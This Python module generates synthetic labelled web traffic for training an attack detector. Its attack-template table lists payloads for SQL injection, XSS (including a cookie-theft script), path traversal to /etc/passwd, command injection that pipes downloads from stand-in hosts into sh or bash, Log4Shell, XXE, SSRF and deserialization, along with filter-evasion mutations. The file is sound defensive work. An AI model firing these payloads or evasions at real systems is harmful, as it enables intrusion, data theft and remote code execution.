"""Synthetic training data for the Brain: normal requests and labelled attacks.

Everything is generated locally from templates and a fixed seed, so the data
is reproducible and no external dataset (or licence) is involved. The output
lives in ``data/`` and is never committed.

Three splits are produced:
  * ``train``   - fits the models.
  * ``test``    - fresh draws of the same templates, used to set thresholds.
  * ``holdout`` - attack templates the models never saw, to measure how well
                  they generalise to new variants.

Run:  python -m brain.datagen --out data/train/dataset.csv
"""

import argparse
import csv
import json
import random
from collections.abc import Callable
from datetime import datetime
from dataclasses import astuple, dataclass, fields
from pathlib import Path
from urllib.parse import quote, quote_plus

from faker import Faker
from faker.utils.text import slugify

COLUMNS = ("path", "query", "body", "label", "family", "template", "split")
HOSTS = ("evil.example", "attacker.test", "203.0.113.7")  # reserved/documentation names
TABLES = ("users", "Users", "accounts", "customers", "orders", "admin", "products")
COLS = ("password", "email", "username", "token", "card_number", "secret", "id")
_DATE_FROM, _DATE_TO = datetime(2016, 1, 1), datetime(2026, 1, 1)
PARAMS = ("q", "search", "id", "name", "file", "page", "redirect", "url", "email", "query", "lang")


@dataclass(frozen=True)
class Sample:
    """One request: its parts, label (1 = attack) and where it came from."""

    path: str
    query: str
    body: str
    label: int
    family: str
    template: str
    split: str


# --- attack templates --------------------------------------------------------
# family -> template name -> payload patterns. {n}, {t}, {c}, {h} are filled in randomly.

ATTACKS: dict[str, dict[str, tuple[str, ...]]] = {
    "sqli": {
        "union": (
            "1' UNION SELECT {c},{c} FROM {t}-- -",
            "' UNION ALL SELECT NULL,{c},{c} FROM {t}--",
            "1 UNION SELECT {n},{c} FROM {t}",
            "x') UNION SELECT {c} FROM {t} WHERE {n}={n}--",
        ),
        "tautology": (
            "' OR '1'='1",
            "\" OR {n}={n} -- ",
            "admin' --",
            "1' OR 'a'='a' #",
            "' OR {n}={n}-- ",
            "') OR ('x'='x",
        ),
        "stacked": (
            "1; DROP TABLE {t}--",
            "'; INSERT INTO {t} VALUES ('x')--",
            "1; EXEC xp_cmdshell('dir')",
            "'; UPDATE {t} SET {c}='x' WHERE {n}={n}--",
        ),
        "error": (
            "' AND extractvalue(1,concat(0x7e,(SELECT {c} FROM {t})))-- ",
            "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT({c},FLOOR(RAND(0)*2))x "
            "FROM information_schema.tables GROUP BY x)a)-- ",
        ),
        "blind": (
            "' AND SUBSTRING((SELECT {c} FROM {t} LIMIT 1),{n},1)='a'-- ",
            "1 AND ASCII(SUBSTR((SELECT {c} FROM {t} LIMIT 1),{n},1))>{n}",
            "' AND (SELECT COUNT(*) FROM {t})>{n}-- ",
        ),
        "timeblind": (  # held out
            "' AND SLEEP({n})-- ",
            "1; WAITFOR DELAY '0:0:{n}'--",
            "' OR pg_sleep({n})--",
            "' AND BENCHMARK(5000000,MD5('a'))-- ",
        ),
    },
    "xss": {
        "script": (
            "<script>alert({n})</script>",
            "<script src=//{h}/x.js></script>",
            "<script>document.location='http://{h}/?c='+document.cookie</script>",
            "</title><script>alert({n})</script>",
        ),
        "event": (
            "<img src=x onerror=alert({n})>",
            "<body onload=alert({n})>",
            "\" onmouseover=\"alert({n})",
            "<input autofocus onfocus=alert({n})>",
            "'><img src=1 onerror=alert({n})>",
        ),
        "uri": (
            "javascript:alert({n})",
            "<a href=\"javascript:alert({n})\">x</a>",
            "data:text/html,<script>alert({n})</script>",
        ),
        "svg": (  # held out
            "<svg onload=alert({n})>",
            "<svg><script>alert({n})</script></svg>",
            "<iframe srcdoc=\"<script>alert({n})</script>\">",
            "<math><mi xlink:href=\"javascript:alert({n})\">x</mi></math>",
        ),
    },
    "traversal": {
        "relative": (
            "../../../../etc/passwd",
            "..\\..\\..\\windows\\win.ini",
            "....//....//....//etc/passwd",
            "../../../../../../etc/shadow",
            "../../../../var/log/auth.log",
        ),
        "absolute": (  # held out
            "/etc/passwd",
            "file:///etc/passwd",
            "C:\\windows\\system32\\drivers\\etc\\hosts",
            "/proc/self/environ",
            "php://filter/convert.base64-encode/resource=index.php",
        ),
    },
    "cmdi": {
        "separator": (
            "; cat /etc/passwd",
            "| whoami",
            "&& id",
            "|| ls -la /",
            "; wget http://{h}/x.sh -O- | sh",
            "x; curl http://{h}/ | bash",
        ),
        "substitution": ("$(whoami)", "$(cat /etc/passwd)", "x$(id)y"),
        "newline": ("\ncat /etc/passwd", "a\nid", "x\nwhoami\n"),
        "backtick": ("`cat /etc/passwd`", "`whoami`", "x`id`y"),  # held out
    },
    "ssti": {
        "jinja": (
            "{{{n}*{n}}}", "{{config.items()}}", "{{''.__class__.__mro__[1].__subclasses__()}}",
            "{{request.application.__globals__}}",
        ),
        "other": ("${{n}*{n}}", "<%= {n}*{n} %>", "#{{n}+{n}}", "*{T(java.lang.Runtime).getRuntime()}"),  # held out
    },
    "nosql": {
        "operator": ('{"$ne": null}', '{"$gt": ""}', "email[$ne]=x", '{"$regex": ".*"}'),
        "where": ('{"$where": "sleep({n})"}', '{"$or": [{}, {"a": "a"}]}', "user[$nin][]=x"),  # held out
    },
    "ldap": {
        "filter": ("*)(uid=*))(|(uid=*", "admin)(&)", "*)(|(objectClass=*)", ")(cn=*))(|(cn=*"),
        "blind": ("*)(|(password={c}*", "admin*)((|userPassword=*)"),  # held out
    },
    "crlf": {
        "header": ("%0d%0aSet-Cookie: id={n}", "x\r\nX-Injected: {n}", "%0d%0aLocation: http://{h}/"),
        "split": ("%0d%0a%0d%0a<b>{n}</b>", "\r\nHTTP/1.1 200 OK\r\n"),  # held out
    },
    "deserialization": {
        "php": ('O:8:"stdClass":0:{}', 'O:{n}:"User":1:{s:4:"name";s:5:"admin";}', 'a:1:{i:0;O:8:"stdClass":0:{}}'),
        "java": ("rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==", "aced0005737200", "!!python/object/apply:os.system ['id']"),  # held out
    },
    "code": {
        "eval": ("eval(base64_decode('{c}'))", "__import__('os').popen('id').read()", "system('id')", "passthru($_GET['{c}'])"),
        "other": (  # held out
            "<?php system($_GET['x']); ?>", "require('child_process').exec('id')",
            "Runtime.getRuntime().exec('id')", "os.system('whoami')",
        ),
    },
    "ssrf": {
        "internal": (
            "http://127.0.0.1:{n}/admin", "http://localhost/server-status", "http://169.254.169.254/latest/meta-data/",
            "http://[::1]:{n}/", "http://192.168.0.{n}/",
        ),
        "scheme": (  # held out
            "gopher://127.0.0.1:{n}/_x", "dict://localhost:{n}/info", "ldap://127.0.0.1/",
            "http://metadata.google.internal/computeMetadata/v1/",
        ),
    },
    "log4shell": {
        "jndi": ("${jndi:ldap://{h}/a}", "${jndi:rmi://{h}/x}", "${jndi:dns://{h}}"),
        "obfuscated": ("${${lower:j}ndi:ldap://{h}/a}", "${${::-j}${::-n}di:ldap://{h}/a}", "${j${::-n}di:ldap://{h}/a}"),  # held out
    },
    "xxe": {
        "entity": (
            '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
            '<!ENTITY % x SYSTEM "http://{h}/e.dtd">',
        ),
        "blind": ('<!DOCTYPE r [<!ENTITY % d SYSTEM "http://{h}/x"> %d;]>',),  # held out
    },
}
HOLDOUT_TEMPLATES = frozenset(
    {
        ("sqli", "timeblind"), ("xss", "svg"), ("traversal", "absolute"), ("cmdi", "backtick"),
        ("ssti", "other"), ("nosql", "where"), ("ldap", "blind"), ("crlf", "split"),
        ("deserialization", "java"), ("code", "other"), ("ssrf", "scheme"),
        ("log4shell", "obfuscated"), ("xxe", "blind"),
    }
)


def _fill(pattern: str, rng: random.Random) -> str:
    return (
        pattern.replace("{n}", str(rng.randint(1, 9999)))
        .replace("{t}", rng.choice(TABLES))
        .replace("{c}", rng.choice(COLS))
        .replace("{h}", rng.choice(HOSTS))
    )


# --- evasion mutations -------------------------------------------------------

def _random_case(text: str, rng: random.Random) -> str:
    return "".join(c.upper() if rng.random() < 0.5 else c.lower() for c in text)


def _sql_whitespace(text: str, rng: random.Random) -> str:
    return "".join(rng.choice(("/**/", "%0a", "%09", "+", "  ")) if c == " " else c for c in text)


def _html_entities(text: str, rng: random.Random) -> str:
    return text.replace("<", "&lt;").replace(">", "&gt;")


def _fullwidth(text: str, rng: random.Random) -> str:
    return text.replace("<", "\uff1c").replace(">", "\uff1e")


def _null_byte(text: str, rng: random.Random) -> str:
    return text.replace("script", "scr%00ipt").replace("select", "sel%00ect")


MUTATIONS: tuple[Callable[[str, random.Random], str], ...] = (
    _random_case, _sql_whitespace, _html_entities, _fullwidth, _null_byte,
)

ENCODERS: tuple[Callable[[str], str], ...] = (
    lambda v: v,  # as is
    lambda v: quote(v, safe=""),  # percent-encoded
    lambda v: quote(quote(v, safe=""), safe=""),  # double-encoded
    lambda v: quote_plus(v),
    lambda v: quote(v, safe="/'\"<>=()*,;-"),  # partial: only awkward bytes
)


BENIGN_ENCODERS = (ENCODERS[0], ENCODERS[1], ENCODERS[3], ENCODERS[4])  # no double-encoding


def _mutate(payload: str, family: str, rng: random.Random) -> str:
    for mutation in MUTATIONS:
        if rng.random() < 0.18:
            if mutation is _sql_whitespace and family != "sqli":
                continue
            payload = mutation(payload, rng)
    return payload


def _place(value: str, rng: random.Random) -> tuple[str, str, str]:
    """Put an (already encoded) value in a query parameter, path segment or body."""
    spot = rng.choices(("query", "path", "json", "form"), weights=(55, 15, 15, 15))[0]
    key = rng.choice(PARAMS)
    if spot == "query":
        extra = f"&page={rng.randint(1, 5)}" if rng.random() < 0.3 else ""
        return "/rest/products/search", f"{key}={value}{extra}", ""
    if spot == "path":
        return f"/rest/products/{value}/reviews", "", ""
    if spot == "json":
        return "/rest/user/login", "", json.dumps({"email": value, "password": "x"})
    return "/api/Feedbacks", "", f"comment={value}&rating={rng.randint(1, 5)}"


def make_attack(rng: random.Random, templates: list[tuple[str, str]], split: str) -> Sample:
    family, name = rng.choice(templates)
    payload = _fill(rng.choice(ATTACKS[family][name]), rng)
    payload = _mutate(payload, family, rng)
    value = rng.choice(ENCODERS)(payload)
    path, query, body = _place(value, rng)
    return Sample(path, query, body, 1, family, name, split)


# --- normal traffic ----------------------------------------------------------

# Natural text that merely *looks* like attack syntax. These keep the false-positive
# rate honest: a model that flags them is just matching keywords.
HARD_NEGATIVES = (
    "select your size", "drop shipping", "union jack flag", "insert coin", "update my address",
    "delete my account", "rock & roll", "AT&T", "C++ book", "O'Brien", "D'Angelo", "l'orange",
    "price <= 20", "5 > 3", "a < b", "script writer", "alert me when back in stock",
    "javascript tutorial", "how to cat a file", "or else", "this and that", "1 = 1 is true",
    "50% off", "buy 1 get 1 free", "x; y", "what's up?", "a -- b", "use #hashtag", "100% juice",
    "path/to/file.txt", "id card holder",
    "where is my order", "from scratch", "having fun", "order by date", "union of states",
    "echo chamber", "sh*t happens", "<3 you", "email me at jane.doe@example.com",
    "café", "crème brûlée", "Müller", "naïve", "São Paulo", "señor", "Zürich", "smörgåsbord",
    "javascript book", "script for a play", "selection of juices", "unionized", "dropdown menu",
    "catalog", "description", "inserted", "updates", "alert", "scripts",
)


# Repeated entries are weighted by how often the real frontend requests them.
STATIC_PATHS = (
    "/", "/", "/", "/rest/user/whoami", "/rest/user/whoami", "/rest/user/whoami", "/rest/user/whoami",
    "/rest/admin/application-configuration", "/rest/admin/application-configuration", "/main.js", "/scripts.js", "/runtime.js", "/polyfills.js", "/styles.css", "/favicon.ico",
    "/robots.txt", "/rest/languages", "/assets/i18n/en.json", "/assets/public/favicon_js.ico",
    "/rest/admin/application-version", "/api/Quantitys", "/socket.io/",
)
# Ordinary page and asset names that happen to contain words attackers also use.
ATTACK_LIKE_NAMES = (
    "javascript", "scripts", "select-language", "union-station", "dropdown", "update-profile",
    "catalog", "insert-card", "delete-account", "order-history", "description", "alert-settings",
)


def _benign_path(rng: random.Random, fake: Faker) -> str:
    choices = (
        (lambda: rng.choice(STATIC_PATHS), 40),
        (lambda: f"/rest/products/{rng.randint(1, 60)}/reviews", 8),
        (lambda: f"/api/Products/{rng.randint(1, 60)}", 8),
        (lambda: f"/rest/basket/{rng.randint(1, 30)}", 4),
        (lambda: f"/assets/public/images/products/{fake.slug()}.jpg", 8),
        (lambda: f"/assets/public/images/{rng.choice(ATTACK_LIKE_NAMES)}.png", 6),
        (lambda: f"/{rng.choice(ATTACK_LIKE_NAMES)}", 6),
        (lambda: f"/{fake.slug()}", 4),
    )
    make, _ = rng.choices(choices, weights=[w for _, w in choices])[0]
    return make()


# Normal people type odd things: links, file paths, code, maths, markdown. These are written as
# templates (not copied from the evaluation set) so the evaluation stays independent.
CODE_SNIPPETS = (
    "for (i = 0; i < {n}; i++) {{ total += i; }}", "if (x > {n} && y < {n}) return true;",
    "print('hello {w}')", "const {w} = items.map(i => i * {n});", "def {w}(a, b): return a | b",
    "the SQL word {kw} is used to {w} rows", "what does {kw} mean in a database?",
    "echo 'done' && exit {n}", "cat notes.txt is a unix command",
)
SQL_WORDS = ("SELECT", "UPDATE", "DELETE", "INSERT", "UNION", "DROP", "WHERE", "ORDER BY")


def _a_date(fake: Faker) -> datetime:
    """A date in a fixed range. (Faker's ``*_this_decade`` is relative to the clock, so the same seed
    would give different data from one run to the next.)"""
    return fake.date_time_between(start_date=_DATE_FROM, end_date=_DATE_TO)


def _email(fake: Faker) -> str:
    """A normal-looking address on a reserved domain. (``fake.email()`` for some locales embeds a year
    taken from the clock, which would make the same seed give different data on different days.)"""
    local = slugify(fake.first_name()) or fake.lexify("????").lower()
    return f"{local}{fake.random_int(1, 2025)}@{fake.random_element(('example.com', 'example.org', 'example.net'))}"


def _odd_text(rng: random.Random, fake: Faker) -> str:
    kind = rng.choice(("url", "posix_path", "win_path", "code", "math", "markdown", "json", "base64",
                       "price", "unicode", "phone", "tags", "datetime"))
    n = rng.randint(2, 99)
    if kind == "url":
        return fake.uri() + (f"?ref={fake.word()}&page={n}" if rng.random() < 0.6 else "")
    if kind == "posix_path":
        return fake.file_path(depth=rng.randint(1, 3))
    if kind == "win_path":
        return f"C:\\Users\\{fake.user_name()}\\Documents\\{fake.file_name()}"
    if kind == "code":
        return rng.choice(CODE_SNIPPETS).format(n=n, w=fake.word(), kw=rng.choice(SQL_WORDS))
    if kind == "math":
        return rng.choice((f"{n}^2 + {n}^2 = {n}^2", f"{n}% of {n * 7} = {n * 7 * n / 100:g}", f"({n} + {n}) * {n} - 1 = {(n + n) * n - 1}"))
    if kind == "markdown":
        return rng.choice((f"# {fake.word().title()}\n* {fake.word()}\n* {fake.word()}", f"#{n} {fake.word()}", f"**{fake.word()}** and _{fake.word()}_"))
    if kind == "json":
        return json.dumps({fake.word(): [n, n + 1], "ok": rng.random() < 0.5})
    if kind == "base64":
        import base64
        return base64.b64encode(bytes(rng.randrange(256) for _ in range(rng.randint(6, 30)))).decode()
    if kind == "price":
        return f"Total ${n}.50 incl. tax, save {n}%"
    if kind == "unicode":
        return fake.sentence() + " \u2713 \u00a9 \u20ac"
    if kind == "phone":
        return fake.phone_number()
    if kind == "tags":
        return ", ".join(fake.words(rng.randint(2, 4)))
    return _a_date(fake).isoformat() + "Z"


def _benign_text(rng: random.Random, fake: Faker) -> str:
    kind = rng.choices(("hard", "words", "name", "address", "email", "sentence", "empty", "odd"),
                       weights=(20, 18, 7, 7, 7, 14, 10, 17))[0]
    return {
        "hard": lambda: rng.choice(HARD_NEGATIVES),
        "words": lambda: " ".join(fake.words(rng.randint(1, 3))),
        "name": fake.name,
        "address": lambda: fake.street_address().replace("\n", " "),
        "email": lambda: _email(fake),
        "sentence": fake.sentence,
        "empty": lambda: "",
        "odd": lambda: _odd_text(rng, fake),
    }[kind]()


LOCALES = ("en_US", "de_DE", "fr_FR", "es_ES", "ja_JP", "ru_RU", "zh_CN")  # accents and non-Latin text are normal traffic


def make_benign(rng: random.Random, fakes: list[Faker], split: str) -> Sample:
    fake = rng.choice(fakes)  # chosen with the seeded rng, so output stays reproducible
    kind = rng.choices(("search", "page", "json_login", "feedback", "review", "socket"),
                       weights=(30, 20, 10, 10, 10, 20))[0]
    if kind == "search":
        # Same parameter names and placements as attacks, so structure alone gives nothing away.
        value = rng.choice(BENIGN_ENCODERS)(_benign_text(rng, fake))
        path, query, body = _place(value, rng)
        return Sample(path, query, body, 0, "benign", "search", split)
    if kind == "page":
        query = rng.choice(("", "", "", f"page={rng.randint(1, 20)}", f"limit={rng.choice((10, 25, 50))}&sort=price",
                            f"lang={rng.choice(('en', 'de', 'fr'))}", f"t={rng.randint(10**12, 10**13)}",
                            "d=" + quote(_a_date(fake).strftime("%a %b %d %Y"))))
        return Sample(_benign_path(rng, fake), query, "", 0, "benign", "page", split)
    if kind == "json_login":
        body = json.dumps({"email": _email(fake), "password": fake.password(length=rng.randint(8, 20), special_chars=True)})
        return Sample("/rest/user/login", "", body, 0, "benign", "json_login", split)
    if kind == "feedback":
        body = json.dumps({"comment": _benign_text(rng, fake), "rating": rng.randint(1, 5), "captcha": str(rng.randint(10, 99))})
        return Sample("/api/Feedbacks", "", body, 0, "benign", "feedback", split)
    if kind == "review":
        body = json.dumps({"message": " ".join(fake.sentences(rng.randint(1, 3))), "author": _email(fake)})
        return Sample(f"/rest/products/{rng.randint(1, 60)}/reviews", "", body, 0, "benign", "review", split)
    query = f"EIO=4&transport=polling&t={fake.pystr(min_chars=8, max_chars=8)}"
    if rng.random() < 0.6:  # the first handshake request has no session id yet
        query += f"&sid={fake.pystr(min_chars=20, max_chars=20)}"
    return Sample("/socket.io/", query, "", 0, "benign", "socket", split)


# --- assembling the dataset ---------------------------------------------------

def generate(seed: int = 42, scale: float = 1.0) -> list[Sample]:
    """Build all splits. ``scale`` shrinks or grows every split (1.0 = about 19k rows)."""
    train_templates = [(f, t) for f, ts in ATTACKS.items() for t in ts if (f, t) not in HOLDOUT_TEMPLATES]
    holdout_templates = sorted(HOLDOUT_TEMPLATES)
    plan = (  # split, benign count, attack count, templates, seed offset
        ("train", 8000, 5000, train_templates, 0),
        ("test", 2000, 1200, train_templates, 1),
        ("holdout", 2000, 1200, holdout_templates, 2),
    )
    samples: list[Sample] = []
    for split, n_benign, n_attack, templates, offset in plan:
        rng = random.Random(seed * 10 + offset)
        fakes = [Faker(locale) for locale in LOCALES]
        for index, fake in enumerate(fakes):
            fake.seed_instance(seed * 10 + offset + index * 1000)
        samples += [make_benign(rng, fakes, split) for _ in range(int(n_benign * scale))]
        samples += [make_attack(rng, templates, split) for _ in range(int(n_attack * scale))]
    return samples


def write_csv(samples: list[Sample], path: Path) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", newline="") as handle:
        writer = csv.writer(handle)
        writer.writerow(COLUMNS)
        writer.writerows(astuple(sample) for sample in samples)


def read_csv(path: Path) -> list[Sample]:
    names = [f.name for f in fields(Sample)]
    with path.open(newline="") as handle:
        return [Sample(**{**row, "label": int(row["label"])}) for row in csv.DictReader(handle) if set(names) <= set(row)]


def main() -> None:
    parser = argparse.ArgumentParser(description="Generate the Brain's synthetic training data.")
    parser.add_argument("--out", type=Path, default=Path("data/train/dataset.csv"))
    parser.add_argument("--seed", type=int, default=42)
    parser.add_argument("--scale", type=float, default=1.0)
    args = parser.parse_args()
    samples = generate(args.seed, args.scale)
    write_csv(samples, args.out)
    print(f"wrote {len(samples)} samples to {args.out}")


if __name__ == "__main__":
    main()
